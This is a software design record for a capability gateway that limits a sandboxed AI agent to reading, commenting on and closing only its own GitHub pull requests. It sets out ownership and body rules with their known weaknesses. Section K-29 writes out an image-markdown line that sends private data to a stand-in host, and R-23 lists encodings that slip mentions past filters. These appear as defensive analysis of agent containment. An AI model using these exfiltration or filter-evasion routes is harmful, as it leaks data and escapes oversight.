# 0006: Pull requests of one's own — routes that know whose pull request it is, and what a body may say

*This is a design record, kept for its reasoning. The specifications ([SPEC.md](../../SPEC.md), [docs/runner.md](../runner.md), [docs/engine.md](../engine.md), [docs/cap.md](../cap.md)) say what is built.*

| | |
|---|---|
| **Status** | **Stages 1 and 2 built** (2026-12-04): the rules with their tests, and the proof from a real guest against the stand-in code host (104 of 104). **Not run against GitHub and not deployed.** What is built is specified in [docs/cap.md](../cap.md). The owner's decisions are in §8 |
| **Owner** | the repository owner |
| **Author** | Claude (a Claude Code session), 2026-12-04, from discussion with the owner and with the first consumer's session |
| **Builds on** | [proposal 0005](0005-capability-gateway.md) (`R-18a`, the `http_route` kind; `R-19`, a push judged from its own bytes; `K-23`); [docs/cap.md](../cap.md), which is what 0005 became; the live check of 2026-12-04 (its record is not published here) |
| **Review** | an adversarial read of the first draft, folded into this one; reviews were held and are not published here |

## 1. Summary

After 0005 an agent in a sandbox can clone, push branches under a prefix, and open a pull request. It cannot learn what became of that pull request, answer a review, close an attempt it has given up, or delete its branch. Each of those is one more operation of GitHub's API, and 0005's `http_route` already carries one operation per capability. Two things are missing before they are safe to grant on a repository that matters, and neither is something GitHub can be asked to hold:

1. **Whose pull request.** An installation token is scoped by repository and by permission (`pull_requests: write`). GitHub has no scope for "the pull requests this App opened". A route `PATCH /repos/{owner}/{repo}/pulls/{number}` granted today closes anyone's.
2. **What a body says.** The gateway judges a route's path and never its body. A comment is speech under the App's name, and an `@`-mention in it notifies a real person. The first consumer acts on what people in a public channel ask of it.

This proposal adds two rules to `http_route`, both off unless a capability asks for them, one refusal word, and a menu of capabilities built from them. It adds no new kind, no new credential, and no new path into the gateway.

## 2. Goals and non-goals

- **`G-21`** An agent can read the state, reviews and comments of a pull request **made from its own branches**, comment on it, close it, and delete its branches; and can do none of these to anything else in the repository.
- **`G-22`** Each operation is its own named capability with its own limits, so a sandbox can hold the reads without the writes.
- **`G-23`** What the gateway holds, it holds itself: nothing here rests on the guest's good behaviour.
- **`NG-21`** Merging. It needs `contents: write` on a route, which 0005 forbids, and stays forbidden.
- **`NG-22`** Issues that are not pull requests, check results, labels, reviewers, reactions. Check results are wanted next (§7, Stage 4) and need a permission the App does not hold.
- **`NG-23`** Making what a read returns safe to act on. Review comments and pull request bodies are written by other people. The gateway returns them as GitHub gave them; a consumer treats them as it treats a fetched page.

## 3. Assumptions and walls

- **`A-18`** A pull request's head branch (`head.ref`) and head repository never change after it is opened. GitHub's API has no way to change either, and renaming a head branch closes the pull request. (No document says "immutable"; this is the absence of a way.)
- **`A-19`** Whoever can create a branch under the prefix in the repository is trusted as the agent is. A collaborator who names a branch `bot/x` and opens a pull request from it has put that pull request within the agent's reach.
- **`H-20`** A route under the ownership rule (`R-22`) is never sent on for a pull request whose head is not a branch under **the calling grant's** prefix **in the same repository**. A fork's branch of the same name is not one, and neither is a pull request another capability or another agent was admitted to.
- **`H-21`** A body under the body rules (`R-23`) is sent on exactly as the guest sent it or not at all. The gateway never rewrites a body.

## 4. Requirements

### `R-22` The ownership rule

Keys on an `http_route` whose upstream is a `github_app`:

```toml
github_pull_head_prefix = "bot/"       # the head branches that make a pull request the caller's
github_pull_placeholder = "number"     # which placeholder names a pull request (the lookup, below)
github_pull_head_key    = "head"       # which key of the body names a new pull request's head (R-23)
```

The prefix is required by either of the other two and means nothing alone. It follows the rules of `git_push`'s `branch_prefix` (a branch is under it when more follows it: `bot/x` is under `bot/`, and `bot/` itself is not), and **a grant may narrow it and never widen it**, by the same key a push's grant uses: `scope = { repos = […], branch_prefix = "bot/agent-a/" }`. So two agents on one menu are held apart by their grants, as their pushes are, and one scope serves an agent's push and its routes.

`--check-config` takes `github_pull_placeholder` only where the template begins `/repos/{owner}/{repo}/pulls/{p}` or `/repos/{owner}/{repo}/issues/{p}`, `{owner}` and `{repo}` being the capability's GitHub placeholders and `{p}` the one named. Anywhere else the number is not a pull request's (`…/issues/comments/{id}`), and the rule would hold nothing. It also requires `pull_requests` among the capability's `permissions` (the lookup uses the capability's own token; no second permission set is minted) and **`per_minute` in the capability's ceiling** (below).

For a call to a capability with `github_pull_placeholder`, after everything 0005 judges:

1. The placeholder's value is a decimal number, 1 to 10 digits, no leading zero. Anything else is refused `scope` with nothing asked of GitHub. This is judged with the path, before a body is read.
2. The gateway asks GitHub for `GET /repos/{owner}/{repo}/pulls/{number}`. The request carries the gateway's own headers and none of the caller's, and no query.
3. The pull request is **the repository's own** if the answer is `200`, its `number` is the one asked for, `head.repo` and `base.repo` are both present with numeric `id`s that are equal, `base.repo.full_name` is a string equal, ignoring ASCII case, to the `owner/repo` asked for, and `head.ref` is a plain branch name (the check `R-23` makes of a new pull request's head). A `base.repo.full_name` that is missing, not a string or another repository's, or a `head.ref` that is no branch name, is an answer about something that was not asked: `upstream_error`, as below. The call is admitted if it is the repository's own **and** `head.ref` begins with the calling grant's prefix. A `404`, a fork, a deleted fork (`head.repo` null), a branch outside the prefix: refused `scope`, with one message for all. A `200` that cannot be judged (not JSON or not an object; `number`, `head`, `base` or `head.ref` missing or of another type; a `repo` that is neither `null` nor an object with an unsigned-integer `id`; another number than the one asked; invalid UTF-8), any other status (a redirect among them: none is followed), an answer over 1 MiB, or no answer: `upstream_error`, and nothing is remembered.
4. What is remembered is **the fact, not the verdict**: `(upstream, owner/repo lowercased, number) → head.ref`, for a repository's own pull requests alone, for at most an hour, in a bounded table. Every call, remembered or not, judges its own grant's prefix against the `head.ref`. **Only a read (`GET`, `HEAD`) takes the remembered head**: a call with any other method always asks, judges the fresh answer, and replaces what is remembered, or forgets it if the pull request is no longer the repository's own (`K-54`). A pull request that is not the repository's own is not remembered. A reload of the menu (`SIGHUP`) forgets the table.

Order and counting: the lookup is made after the body rules, after the minute's and the concurrency's limits are taken and **after the day's count is taken**. A call that makes the gateway speak to GitHub is a counted call, whether it is then admitted or not. A **read** of a pull request whose head is already remembered and is not the caller's is refused before the count, nobody having been asked: it spends none of the day. A write for the same pull request always asks, so it is counted: a refused write spends a unit of the day where a refused read does not. One counted call is at most four requests to GitHub (the lookup and the call, each made once more after a `401`), which is why `per_minute` is required: without it a day's count could be spent in one burst against a quota every agent of the installation shares.

Why the head branch and not the author: a pull request does not say which App opened it (`performed_via_github_app` is on issues and comments, not on pull requests), a bot's login would have to be looked up and can change, and the branch is what 0005 already holds the agent to. A pull request a person opens from the agent's branch is within reach, and should be: its content is the agent's.

*Acceptance:* against the stand-in code host, for each route of §5 that has a number: a pull request whose head is under the prefix is reached; one whose head is another branch, one from a fork with a branch of the same name, one whose `head.repo` is null, one that does not exist, and a number that is not a number are each refused `scope`, and for each the stand-in saw the lookup (or nothing, for the last) and never the call itself. Two capabilities of two prefixes and one pull request: the second is refused though the first was admitted. Two grants of one capability, one narrowed: the same. A second call for an admitted pull request makes no second lookup. The day's count moves for a refused lookup. A redirect answered to the lookup is `upstream_error` and nothing follows it.

### `R-23` Body rules

Optional keys on any `http_route` whose methods take a body (`--check-config` refuses them beside `GET` or `HEAD`):

```toml
body_keys   = ["title", "body", "head", "base", "draft"]   # required by every rule below; never empty
no_mentions = ["title", "body"]                            # keys of body_keys
body_values = { state = ["closed"] }                       # keys of body_keys: the strings each may be
```

and `github_pull_head_key` (`R-22`), which must be one of `body_keys`.

With `body_keys` the body is judged from its own bytes, whatever its `Content-Type` says:

- It is **one JSON object**. Anything else is refused.
- **No key twice.** GitHub keeps the last of two, and a rule that read the first would be judging something else.
- **No key that is not listed.**
- **Every value is a string, a number or a boolean.** An array or an object under an allowed key is refused: nothing nested is read, so nothing nested is sent.
- A `no_mentions` key's value, where the key is present, is a string that holds **no `@`, no `&#` and no `&commat`** (the last in any case).
- A `body_values` key's value, where the key is present, is one of the strings listed.
- The `github_pull_head_key`'s value is present, is a string, is a plain branch name (no `:`, so not another owner's), and begins with the calling grant's prefix.

**The mention rule is off unless a capability asks for it** (the owner, 2026-12-04: mentions are to be supported, and the rule an option). **Where it is on, it is "no `@` at all" on purpose.** Every narrower rule tried was a bet on GitHub's renderer, whose pattern is not published, and lost: `_x_@name` (emphasis eats the `_`), `@&#110;ame` (a reference becomes a letter after the `@`), `&#64name` without its `;` and `&#4294967360;name` inside an HTML block all render as mentions (seen 2026-12-04 through GitHub's own Markdown renderer). The cost is that a mail address, `@param` and `@scope/package` cannot be written as they are. The last two are mentions to GitHub anyway, of whoever holds those names. A consumer that must show an `@` writes `＠` (U+FF20), which GitHub does not read as one.

With the head key, `github.pr` opens pull requests from the agent's branches alone, which is what makes "a pull request of one's own" and "a pull request the agent opened" the same set.

A body under rules is sent on as `application/json`, whatever the caller called it.

A body the rules refuse is refused **`content`** (`422`), a word of its own: a caller is told "change what you sent", which `scope` ("this is not yours to touch") does not say. A head outside the prefix is `scope`. Body rules are judged before the day's count is taken, so a `content` refusal spends none of the day. The word joins the gateway's list and the broker's `CAP_WORDS`, which a test holds together.

*Acceptance:* unit tests of the rules over a table of bodies: each form above, both ways; the strings named above as refused; a value nested deeper; a key twice; invalid JSON; an array; a body with no head. Against the stand-in: a comment with an `@` is refused `content` and never arrives; the same comment without it arrives byte for byte; a `PATCH` with `state` `open` is refused.

### `R-24` Deleting one's branches

Nothing new: `allow_delete = true` on a `git_push` (0005). A push may then delete a ref under `branch_prefix` and no other. Deleting the head branch of an open pull request closes it.

## 5. The menu this makes

All on the `github_app` upstream, each with `github_pull_head_prefix = "bot/"`, and `github_pull_placeholder = "number"` unless noted.

| capability | operation | permissions | body rules |
|---|---|---|---|
| `github.pr` (0005's, amended) | `POST /repos/{owner}/{repo}/pulls` | `pull_requests = "write"`, `contents = "read"` | `body_keys` `title`, `body`, `head`, `base`, `draft`; `github_pull_head_key` `head`; optionally `no_mentions` `title`, `body`. No lookup: there is no number yet |
| `github.pr.read` | `GET …/pulls/{number}` | `pull_requests = "read"` | |
| `github.pr.reviews` | `GET …/pulls/{number}/reviews` | `pull_requests = "read"` | |
| `github.pr.review-comments` | `GET …/pulls/{number}/comments` | `pull_requests = "read"` | |
| `github.pr.comments` | `GET …/issues/{number}/comments` | `pull_requests = "read"` | |
| `github.pr.comment` | `POST …/issues/{number}/comments` | `pull_requests = "write"` | `body_keys` `body`; optionally `no_mentions` `body` |
| `github.pr.close` | `PATCH …/pulls/{number}` | `pull_requests = "write"` | `body_keys` `state`; `body_values` `state` is `closed`. It closes and does not reopen |

The lists take `per_page` and `page` and no other query. Because the ownership lookup is `GET …/pulls/{number}`, the `issues/{number}` routes reach a pull request and never a plain issue.

Whether each permission set is enough is GitHub's documentation's word (read 2026-12-04), not something run. `github.pr` taught that the two can differ. The live check is extended to run every row (§7).

## 6. Known weaknesses

- **`K-27` An agent may mention anyone unless the menu says otherwise**, and where the menu does say, the rule refuses harmless text: every `@`, and every numeric character reference. That is the price of not guessing at a renderer (`R-23`).
- **`K-28` Other things a body can set off are not held.**
  - **Closing keywords.** `Fixes #12`, or `Fixes other-owner/other-repo#5`, in a pull request's description closes that issue when a person merges the pull request to the default branch. The agent cannot merge; the person who does is shown the link. It still reaches past `G-21`'s "nothing else".
  - **References.** `#123`, or a link to an issue anywhere on GitHub, puts a line on that issue's timeline.
  - **Review requests.** Opening a pull request asks the owners of the paths it touches for review (`CODEOWNERS`): what a branch changes chooses who is told.
  - **Subscribers.** A comment notifies everyone subscribed to the pull request. The limits bound how often.
- **`K-29` An image in a body is a way out of a closed network.** A guest that can read a private repository (`git.fetch`) and write a comment or a pull request's description can put `![](https://elsewhere.example/?q=<what it read>)` in it. GitHub fetches the image through its proxy when someone views the page or opens the mail, and the proxy's request carries the whole address. The proxy hides the viewer; it does not hide the data. For a sandbox whose profile is `deny-all` this is the one route to a host of the guest's choosing. Not held by this proposal (`Q-50`).
- **`K-30` One lookup more for the first call to each pull request in an hour**, and so one more thing that can be slow or fail. It is counted in the call's own time limit.
- **`K-31` `A-19`.** The rule is "from a branch under the prefix", not "opened by this agent". Two agents whose grants carry the same prefix reach each other's pull requests; narrow each grant's `branch_prefix`.
- **`K-32` A read returns more than the review.** `GET …/pulls/{number}` carries both whole repository objects, requested teams, the milestone and labels; the comment lists carry their authors. All of it is text other people wrote or chose, and all of it goes wherever the consumer's model runs.
- **`K-33` A repository deleted and made again under its name**, with the App installed on the new one, has its numbers start over. A remembered pull request then names a different one for up to an hour.
- **`K-54` A read may be up to an hour stale** (the ids K-34 to K-53 are proposal 0007's). A remembered head is believed by reads for the hour, so after a head branch is deleted and made again, a repository is renamed away or deleted and made again under its name, or a pull request stops being the repository's own, a read may be admitted (or refused) on the old fact. Writes always ask and are not affected, and what a write learns replaces the remembered head. `SIGHUP` forgets it all. See also `K-33`.

## 7. Stages

1. **The rules:** `R-22` and `R-23` in `sb-cap` with their tests; `content` in the gateway and the broker; `--check-config`'s refusals; docs/cap.md.
2. **The proof:** the stand-in code host answers the new routes; the proof's menu and `scripts/cap_smoke.py` gain the §5 capabilities and `R-22`'s and `R-23`'s acceptance, from a real guest.
3. **The live check:** `scripts/cap_live_check.py` runs each §5 row against GitHub on the scratch repository, and with `allow_delete` removes the branches it made. Deployed and run by the host's operator on the owner's go.
4. **Check results** (after the owner adds `checks` and `statuses` read to the App): `GET …/commits/{ref}/check-runs` and `…/status`, held to a commit that is the head of a pull request of one's own. Designed then.

## 8. For the owner

- **`Q-45`** *Answered 2026-12-05: yes.* "Its own" is "from a branch under the prefix" (`A-19`, `K-31`). The alternative, "opened by the App", costs a lookup of the bot's identity and still cannot tell two agents of one App apart.
- **`Q-46`** *Answered 2026-12-04:* mentions are supported; `no_mentions` is an option a menu turns on for a capability, and is "no `@` at all" where it is on. Narrower rules were tried and each let a real mention through. What an agent writes at a stranger's asking is then the consumer's to hold.
- **`Q-47`** *Answered 2026-12-05: yes, on the scratch repository.* `allow_delete` for the first consumer: an agent that can delete its branches can close its own pull requests that way, and lose its own work. Nothing else is in reach.
- **`Q-48`** *Answered 2026-12-05: the reads in its reading set, comment and close in its working set.* Which grant sets the first consumer gets: reads alone, or reads with comment and close. **On a public repository anyone can write what the reads return**, and with reads and comment together anyone can keep an agent answering, up to its day's count.
- **`Q-49`** Stage 4 needs `checks` and `statuses` read on the App.
- **`Q-50`** `K-29`: before an agent holds both a read of a private repository and a way to write a body, should bodies be held to no images (`![`, and HTML altogether)? It costs the agent `<` in prose, which code needs. Not built. The owner (2026-12-04) wants it an option, designed with the scanning of what leaves (a later proposal), not a rule of this one.

## 9. Changelog

| | |
|---|---|
| 2026-12-04 | Drafted. |
| 2026-12-04 | After the first review and the implementer's own findings, before anything was built to the first text: the remembered fact is the head branch and each call judges its own prefix (`F-1`); a grant narrows the prefix (`F-4`); the lookup's key only where the number is a pull request's (`F-5`); no `@` at all (`F-2`); values are scalars and no key twice (`F-3`); `body_values`, so close does not reopen (`F-7`); `body_prefixes` became `github_pull_head_key`, one prefix for the lookup and the head; `K-28` widened, `K-29` (images), `K-32`, `K-33`, `Q-50` added (`F-6`, `F-8`, `F-9`). |
| 2026-12-04 | Stages 1 and 2 built. As built: `Q-46` answered by the owner (mentions supported; the rule optional); a pull request whose head is remembered and is not the caller's is refused before the day's count; the number's form is judged with the path; "under the prefix" means more follows it; the lookup's answer must carry the number asked; a body under rules leaves as `application/json`; a menu reload forgets what was remembered. |
| 2026-12-05 | The owner's answers: `Q-45` yes; `Q-47` yes on the scratch repository; `Q-48` reads in the reading set, comment and close in the working set; the refusal word `content` (`422`) and the body shapes of §5 confirmed. |
| 2026-12-05 | An outside read (Codex) raised three points, all taken: `R-22`'s answer must also carry `base.repo.full_name` equal, ignoring case, to the repository asked for, and a `head.ref` that is a plain branch name, else `upstream_error` (point 3); only reads take the remembered head, a write always asks and refreshes or forgets it, and so a refused write is counted (points 3 and 4, order and counting); the live check says in its summary and report what it was not asked to show (`NOT SHOWN:`). `K-54` (a read may be up to an hour stale) added; no id renumbered. |
| 2026-12-05 | After the code review of Stages 1-2: a `200` that is not an answer the gateway can judge is `upstream_error`, not `scope` (`R-22` point 3). `scope` is for what the code host says plainly is not the repository's own: `404`, a fork, a gone fork, a branch outside the prefix. |
